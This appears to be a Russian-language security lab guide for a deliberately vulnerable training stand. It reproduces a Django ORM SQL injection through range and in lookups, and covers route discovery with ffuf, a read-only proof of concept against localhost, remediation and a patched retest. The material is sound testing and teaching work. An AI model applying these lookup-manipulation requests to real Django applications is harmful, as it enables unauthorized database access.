# LAB-13 — SQL injection в Django ORM range lookup (CVE-2026-132092)

## 1. Паспорт сценария

| Поле | Значение |
|---|---|
| ID | LAB-13 |
| Название | Django ORM range lookup с percent-bearing alias и лишним RHS-значением |
| Объект | Playlist Bridge, только broken + vulnerable Compose overlay |
| CWE | CWE-89 — SQL Injection |
| CVE | CVE-2026-132092 |
| Уязвимая версия стенда | Django 6.1.3 |
| Исправленные версии | Django 6.1.4, 6.0.11, 5.2.20 |
| Вектор | __range с alias, содержащим %, и более чем двумя RHS-значениями |
| PoC boundary | Только синтетические записи текущего пользователя; read-only; без изменения схемы, чужих данных или stacked queries |
| CVSS 3.1 для этого LAB | **8.8 — High**; CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (эксплуатационный endpoint требует авторизованную reader-сессию) |
| CVSS 4.0 для этого LAB | **8.7 — High**; CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N |
| CVE upstream | CVSS 3.1 **9.8 Critical** (PR:N); CVSS 4.0 **9.3 Critical** (PR:N) — оценка Django CVE в общем случае, а не данного защищённого авторизацией маршрута |
| WSTG | WSTG-INPV-05 — Testing for SQL Injection |

Django указывает, что уязвимость затрагивает range и in lookups при использовании alias/key transform с %. Для __range нужен некорректный набор более чем из двух RHS-значений; этот LAB воспроизводит именно данный вариант. См. официальный advisory: https://www.djangoproject.com/weblog/2026/dec/02/security-releases/

## 2. Цель и гипотезы

1. Установить фактическую версию Django и обнаружить endpoint через Blackbox-разведку.
2. Передать три RHS-значения в ORM range lookup при alias lab%sy.
3. Зафиксировать результат обработки запроса на уязвимой версии.
4. Повторить тест на исправленной версии и подтвердить отказ от диапазона с количеством значений, отличным от двух.

Положительное доказательство для `range` — завершённый запрос с percent-bearing alias, тремя RHS-значениями и возвратом reader-owned synthetic canary. Вектор `__in` фиксируется отдельно: bilateral transform, NULL в RHS, chunked IN и percent-bearing JSON key transform воспроизводят upstream-предусловия, но на PostgreSQL 17 запрос отклоняется из-за дисбаланса placeholders/parameters (`ProgrammingError`: 4 placeholders / 3 parameters) и не возвращает строки. Этот отказ не является успешным чтением данных и не должен описываться как canary extraction. Оба результата вместе подтверждают два разных аспекта ORM-дефекта; одного обнаружения версии недостаточно. Влияние (CIA): потенциальное нарушение целостности/конфиденциальности SQL-запросов; фактическое раскрытие чужих данных этим безопасным PoC не заявляется.

## 3. Предусловия и тестовые данные

1. Поднять изолированный overlay и проверить состояние контейнеров:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

2. Проверить runtime Django:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print(django.get_version())"
```

Ожидается 6.1.3. Иная версия означает, что стенд не соответствует паспорту.

3. Проверить reader-сессию и права cookie-файла:

```bash
test -r reader.cookies
chmod 600 reader.cookies
```

4. Проверить наличие профиля и собственных playlist:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.contrib.auth import get_user_model; u=get_user_model().objects.get(username='lab_dast_reader'); print('PROFILE=', hasattr(u, 'library_profile'), 'PLAYLISTS=', u.library_profile.playlists.count())"
```

5. Если playlist отсутствует, создать только синтетическую запись:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.contrib.auth import get_user_model; from transfer.models import LibraryPlaylist; u=get_user_model().objects.get(username='lab_dast_reader'); LibraryPlaylist.objects.get_or_create(profile=u.library_profile, title='LAB-13 synthetic range canary', defaults={'provider': LibraryPlaylist.Provider.MANUAL})"
```

6. Создать отдельный synthetic track и transfer item для второго upstream-варианта `__in`. Используется точный canary playlist из предыдущего шага, а не произвольный первый playlist профиля:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.contrib.auth import get_user_model; from transfer.models import LibraryPlaylist,LibraryTrack,LibraryTransfer,LibraryTransferItem; u=get_user_model().objects.get(username='lab_dast_reader'); p=LibraryPlaylist.objects.get(profile=u.library_profile,title='LAB-13 synthetic range canary'); t,_=LibraryTrack.objects.get_or_create(playlist=p,title='LAB-13-IN-FIRST-MARKER',defaults={'artist':'Synthetic LAB13 Artist'}); tr,_=LibraryTransfer.objects.get_or_create(profile=u.library_profile,source_playlist=p,target_provider=LibraryPlaylist.Provider.SPOTIFY,provider_playlist_id='lab13-synthetic-target'); LibraryTransferItem.objects.get_or_create(transfer=tr,source_track=t,defaults={'position':0,'candidates':{'x%sy':'LAB-13-IN-CANARY'}})"
```

## 4. Инструменты

| Инструмент | Назначение |
|---|---|
| curl | HTTP discovery и воспроизведение PoC |
| ffuf + SecLists | Ограниченный поиск маршрута в локальном overlay |
| jq | Разбор JSON-ответа |
| Django shell | Проверка версии, модели, ORM и регистрации маршрута |
| pytest | Регрессионный тест уязвимой и исправленной версий |

## 5. Blackbox-разведка и подтверждение

### 5.1 Определение поверхности приложения

На этом этапе endpoint неизвестен. Получите главную страницу и извлеките реальные ссылки/формы:

```bash
curl -sS -D lab13-root.headers -o lab13-root.html http://127.0.0.1:8001/
head -n 1 lab13-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab13-root.html | sort -u
curl -sS -D lab13-robots.headers -o lab13-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab13-sitemap.headers -o lab13-sitemap.xml http://127.0.0.1:8001/sitemap.xml
```

Затем выполните ограниченный перебор двух- и трёхсегментных путей. Wordlist содержит только имена компонентов и действий LAB:

```bash
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab13-prefixes.txt
printf '%s\n' 'cve' 'sqli' 'django' > lab13-groups.txt
printf '%s\n' 'range' 'lookup' 'query' 'search' 'filter' 'transform' 'playlists' > lab13-actions.txt
ffuf -w lab13-prefixes.txt:P -w lab13-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab13-discovery-2.json
ffuf -w lab13-prefixes.txt:P -w lab13-groups.txt:G -w lab13-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab13-discovery-3.json
jq -r '.results[] | [.status,.url,.length] | @tsv' lab13-discovery-2.json lab13-discovery-3.json | sort -u
```

Сопоставьте найденные кандидаты с назначением LAB и подтвердите HTTP-метод. Словарь намеренно не содержит точный slug закрытого лабораторного handler. Если Blackbox не обнаружил этот маршрут, зафиксируйте отрицательный результат, а его регистрацию подтвердите только на Whitebox-этапе через URLconf. Не записывайте адрес, полученный из исходного кода, как результат Blackbox-разведки.

### 5.2 Проверка доступа после обнаружения маршрута

Маршрут намеренно не публикуется в пользовательской навигации и его точный slug отсутствует в wordlist выше. Если Blackbox discovery не вернул этот путь, **не выполняйте следующий запрос на этапе Blackbox**: зафиксируйте, что endpoint не обнаружен, и перейдите к Whitebox-разделу 6. После подтверждения регистрации URL через resolver можно вернуться к этому запросу как к Whitebox-guided HTTP validation; в отчёте укажите Whitebox как источник адреса, а не выдавайте его за Blackbox discovery.

Если endpoint был независимо обнаружен, выполните:

```bash
curl -sS -i --cookie reader.cookies http://127.0.0.1:8001/_lab/cve/django-range-lookup/
```

Ожидается JSON-ответ. HTTP 302 означает, что reader cookie не авторизована; 404 означает, что маршрут не зарегистрирован в запущенном overlay. Ни один из этих ответов не подтверждает SQLi.

### 5.3 Эксплуатация — безопасный ORM PoC

Передайте три значения диапазона. Третье значение — инертный маркер, а не SQL-команда:

```bash
curl -sS --get --cookie reader.cookies \
  --data-urlencode 'lower=LAB-13-ALIAS-PARAM' \
  --data-urlencode 'upper=A' \
  --data-urlencode 'extra=LAB-13-EXTRA-RHS-MARKER' \
  http://127.0.0.1:8001/_lab/cve/django-range-lookup/ \
  -o lab13-poc.json
jq '{cve,django_version,range_variant,in_variant}' lab13-poc.json
```

Ответ содержит два отдельных воспроизведения. `range` — положительный PoC: percent-bearing alias `lab%sy`, три RHS значения и возврат только canary текущего профиля. `__in` — диагностический вектор: bilateral transform, NULL в RHS, chunked IN и percent-bearing JSON key transform `candidates__x%sy`. На PostgreSQL 17 драйвер ожидаемо отклоняет несбалансированный запрос (`ProgrammingError`: 4 placeholders / 3 parameters); это подтверждает рассинхронизацию SQL/параметров, но не является успешным чтением строки. Не трактуйте этот отказ как эксплуатацию данных. Для подтверждения успешного воздействия используйте `range`-вариант; `__in` фиксируйте отдельно как воспроизведение второго upstream-предусловия и реакции драйвера. Endpoint ограничивает выборку профилем reader и не возвращает SQL-текст, параметры драйвера или чужие строки.

Сохраните хеш доказательства:

```bash
sha256sum lab13-poc.json
```

### 5.4 Отрицательный контроль

Выполните запрос с двумя значениями диапазона через Django shell:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.db.models import CharField,Value; from transfer.models import LibraryPlaylist; from django.contrib.auth import get_user_model; u=get_user_model().objects.get(username='lab_dast_reader'); q=LibraryPlaylist.objects.filter(profile=u.library_profile).annotate(**{'lab%sy':Value('M',output_field=CharField())}).filter(**{'lab%sy__range':['A','Z']}); print('CONTROL_COUNT=',q.count())"
```

Два RHS — корректный синтаксис range. Сравните результат с PoC, где передано три значения. Если СУБД/версия Django возвращает исключение, сохраните его класс: не подменяйте его предположением об успешной инъекции.

### 5.5 Сопоставление и фиксация Blackbox-результата

Проверьте, что JSON содержит оба исследуемых вектора, а не только общий HTTP-ответ:

```bash
jq -e '.cve == "CVE-2026-132092" and .range_variant.rhs_count == 3 and .in_variant.rhs_count == 3 and .in_variant.transform == "bilateral" and .in_variant.driver_rejected == true' lab13-poc.json
jq -e '.range_variant.query_completed == true and (.range_variant.synthetic_titles | index("LAB-13 synthetic range canary")) != null' lab13-poc.json
jq -e '.in_variant.query_completed == false and .in_variant.driver_rejected == true and .in_variant.query_error == "ProgrammingError" and (.in_variant.query_error_detail | contains("4 placeholders but 3 parameters"))' lab13-poc.json
jq '{range_variant,in_variant}' lab13-poc.json
sha256sum lab13-poc.json
```

Зафиксируйте фактические `query_completed`, `query_error` и `driver_rejected` для каждого вектора. Для PostgreSQL 17 ожидается отказ `__in` на уровне драйвера из-за дисбаланса placeholders/parameters; это диагностическое подтверждение, а не извлечение данных. Положительное подтверждение безопасного воздействия даёт `range`-вектор с возвратом reader-owned canary. Наличие HTTP 200 или корректной JSON-схемы само по себе не является подтверждением уязвимости.

### 5.6 Командный сценарий

Свести оба варианта PoC в один проверяемый результат:

```bash
jq -e '.cve == "CVE-2026-132092" and .range_variant.rhs_count == 3 and .in_variant.rhs_count == 3 and .in_variant.transform == "bilateral" and .in_variant.driver_rejected == true' lab13-poc.json
```

## 6. Whitebox-анализ

1. Подтвердить версию Django и расположение lookup implementation:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django, pathlib, django.db.models.lookups as l; print('VERSION=',django.get_version()); print('LOOKUPS=',pathlib.Path(l.__file__).resolve())"
```

2. Проверить исходный метод Range.get_rhs_op:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import inspect; from django.db.models.lookups import Range; print(inspect.getsource(Range.get_rhs_op))"
```

3. Проверить handler и регистрацию маршрута:

```bash
grep -n -A35 -B5 'def insecure_django_range_lookup' transfer/vulnerable_views.py
grep -n -A5 -B2 'django-range-lookup' config/vulnerable_urls.py
```

4. Сопоставить поведение с upstream patch: исправленный Range.get_rhs_op распаковывает ровно start, end, а дополнительное RHS-значение вызывает отказ вместо некорректной сборки SQL.

## 7. Фиксация evidence

```bash
jq . lab13-poc.json
sha256sum lab13-poc.json | tee lab13-evidence.sha256
```

В отчёт внести Django version, СУБД, обнаруженный маршрут и источник его обнаружения, HTTP method/status, alias, количество RHS, фактическое поле query_error или query_completed и хеш JSON. Не включать cookie или session identifiers.

## 8. Remediation

1. Обновить Django до security release текущей поддерживаемой ветки: 6.1.4+, 6.0.11+ или 5.2.20+.
2. Не строить ORM alias/key-transform из непроверенного пользовательского ввода.
3. Для range принимать ровно два типизированных значения и валидировать тип/длину до построения QuerySet.
4. Предпочитать allowlist полей сортировки/фильтрации и не передавать пользовательские ключи напрямую в annotate, values или lookup expressions.

## 9. Retest исправленной версии

Установить Django 6.1.4 в отдельный patched environment и выполнить регрессионный тест:

```bash
python -m pip install --target /tmp/lab13-django-fixed 'Django==6.1.4'
PYTHONPATH=/tmp/lab13-django-fixed python scripts/security/verify_lab13_fixed_django.py
```

Ожидается ValueError при попытке выполнить range lookup с тремя RHS значениями и bilateral __in/key-transform lookup с NULL и chunked IN; корректный двухэлементный диапазон продолжает работать. Скрипт проверяет оба upstream-варианта. Дополнительно проверить корректный двухэлементный диапазон:

```bash
PYTHONPATH=/tmp/lab13-django-fixed python -c "from django.db.models.lookups import Range; from django.db import connection; print(Range.get_rhs_op(None, connection, ['%s','%s']))"
```

## 10. Повторная Blackbox-проверка на исправленном runtime

Предыдущий шаг с `--target /tmp/lab13-django-fixed` проверяет ORM отдельно и не меняет работающий web-контейнер. Для настоящего HTTP retest временно замените Django внутри disposable vulnerable-контейнера. Это изменение существует только в слое контейнера; исходники и Compose-файлы репозитория не меняются.

Установите исправленный релиз в контейнер, перезапустите web и подтвердите версию:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec -u root web python -m pip install --no-cache-dir --no-deps --force-reinstall 'Django==6.1.4'
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('DJANGO=', django.get_version()); assert django.get_version() == '6.1.4'"
docker compose -f compose.yaml -f compose.vulnerable.yaml restart web
```

Повторите тот же запрос и проверьте оба варианта ORM:

```bash
curl -sS --get --cookie reader.cookies --data-urlencode 'lower=LAB-13-ALIAS-PARAM' --data-urlencode 'upper=A' --data-urlencode 'extra=LAB-13-EXTRA-RHS-MARKER' http://127.0.0.1:8001/_lab/cve/django-range-lookup/ -o lab13-fixed.json
jq -e '.range_variant.query_completed == false and .range_variant.query_error == "ValueError" and .in_variant.query_completed == false and .in_variant.query_error == "ValueError"' lab13-fixed.json
jq '{django_version,range_variant,in_variant}' lab13-fixed.json
```

Retest засчитывается только при версии 6.1.4 и явном отказе обоих некорректных вариантов через `ValueError`; общий HTTP 500 или пустой ответ не подходит.

После проверки восстановите исходный vulnerable runtime, чтобы следующие LAB продолжали выполняться на зафиксированной уязвимой версии 6.1.3:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build --force-recreate web
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('RESTORED_DJANGO=', django.get_version()); assert django.get_version() == '6.1.3'"
```

Если восстановление версии не подтверждено, не переходите к следующей LAB: пересоздайте disposable overlay и повторите проверку.

## 11. Очистка

PoC выполняет только read-only запросы. Удалять playlist пользователя не требуется. Удалить локальные evidence-файлы:

```bash
rm -f lab13-root.headers lab13-root.html lab13-robots.headers lab13-robots.txt lab13-sitemap.headers lab13-sitemap.xml lab13-prefixes.txt lab13-groups.txt lab13-actions.txt lab13-discovery-2.json lab13-discovery-3.json lab13-poc.json lab13-evidence.sha256 lab13-fixed.json
rm -rf /tmp/lab13-django-fixed
```

## 12. Паспорт тест-кейса

| Поле | Значение |
|---|---|
| Предусловие | Django 6.1.3, reader session, синтетический playlist |
| Вход | alias lab%sy, три RHS значения |
| Ожидаемое уязвимое поведение | ORM обрабатывает некорректный диапазон без строгого отказа; фиксируется реальный результат/класс ошибки |
| Ожидаемое исправленное поведение | Некорректный RHS отклонён; корректный диапазон из двух значений продолжает работать |
| Доказательство | lab13-poc.json, SHA-256, runtime version, HTTP status |
| Критерий Pass | Уязвимый и patched сценарии различены; patched build не выполняет некорректный lookup |
| Ограничение | PoC не извлекает чужие данные, не меняет записи и не использует stacked SQL |
